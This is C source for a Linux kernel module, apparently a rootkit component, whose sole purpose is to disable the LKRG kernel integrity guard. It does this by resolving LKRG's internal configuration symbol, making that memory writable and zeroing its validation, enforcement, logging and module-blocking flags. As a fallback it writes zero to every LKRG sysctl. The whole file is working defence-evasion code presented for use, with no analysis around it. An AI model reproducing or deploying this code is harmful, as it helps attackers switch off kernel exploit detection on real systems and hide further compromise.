#include <linux/module.h>
#include <linux/mm.h>
#include <linux/fs.h>
#include <linux/string.h>

#include "ftrace_helper.h"
#include "lkrg_bypass.h"

struct lkrg_conf {
	unsigned int p_smep_validate;
	unsigned int p_smap_validate;
	unsigned int p_pcfi_validate;
	unsigned int p_pint_validate;
	unsigned int p_kint_validate;
	unsigned int p_log_level;
	unsigned int p_block_modules;
	unsigned int p_msr_validate;
	unsigned int p_heartbeat;
	unsigned int p_interval;
	unsigned int p_umh_validate;
	unsigned int p_smep_enforce;
	unsigned int p_smap_enforce;
	unsigned int p_pcfi_enforce;
	unsigned int p_pint_enforce;
	unsigned int p_kint_enforce;
	unsigned int p_trigger;
	unsigned int p_hide_lkrg;
	unsigned int p_umh_enforce;
	unsigned int p_profile_validate;
	unsigned int p_profile_enforce;
};

static void zero_conf(struct lkrg_conf *c)
{
	unsigned long addr = (unsigned long)c;

	if (!mem_rw(addr))
		return;

	c->p_kint_validate   = 0;
	c->p_kint_enforce    = 0;
	c->p_pint_validate   = 0;
	c->p_pint_enforce    = 0;
	c->p_pcfi_validate   = 0;
	c->p_pcfi_enforce    = 0;
	c->p_umh_validate    = 0;
	c->p_umh_enforce     = 0;
	c->p_msr_validate    = 0;
	c->p_smep_validate   = 0;
	c->p_smep_enforce    = 0;
	c->p_smap_validate   = 0;
	c->p_smap_enforce    = 0;
	c->p_log_level       = 0;
	c->p_block_modules   = 0;
	c->p_profile_validate = 0;
	c->p_profile_enforce  = 0;
	wmb();

	mem_ro(addr);
}

static bool lkrg_sysctl_write(const char *path, const char *val)
{
	struct file *f;
	loff_t pos = 0;
	ssize_t n;

	f = filp_open(path, O_WRONLY, 0);
	if (IS_ERR(f))
		return false;
	n = kernel_write(f, val, strlen(val), &pos);
	filp_close(f, NULL);
	return n > 0;
}

static void lkrg_sysctl_bypass(void)
{
	static const char * const ctl[] = {
		"/proc/sys/lkrg/kint_validate",
		"/proc/sys/lkrg/kint_enforce",
		"/proc/sys/lkrg/pint_validate",
		"/proc/sys/lkrg/pint_enforce",
		"/proc/sys/lkrg/pcfi_validate",
		"/proc/sys/lkrg/pcfi_enforce",
		"/proc/sys/lkrg/umh_validate",
		"/proc/sys/lkrg/umh_enforce",
		"/proc/sys/lkrg/msr_validate",
		"/proc/sys/lkrg/smep_validate",
		"/proc/sys/lkrg/smep_enforce",
		"/proc/sys/lkrg/smap_validate",
		"/proc/sys/lkrg/smap_enforce",
		"/proc/sys/lkrg/log_level",
		"/proc/sys/lkrg/block_modules",
		"/proc/sys/lkrg/profile_validate",
		"/proc/sys/lkrg/profile_enforce",
	};
	int i;

	for (i = 0; i < ARRAY_SIZE(ctl); i++)
		lkrg_sysctl_write(ctl[i], "0");
}

void lkrg_bypass_init(void)
{
	struct lkrg_conf *conf;

	conf = (struct lkrg_conf *)resolve_sym("p_ro");
	if (conf && mem_available()) {
		zero_conf(conf);
		return;
	}

	lkrg_sysctl_bypass();
}
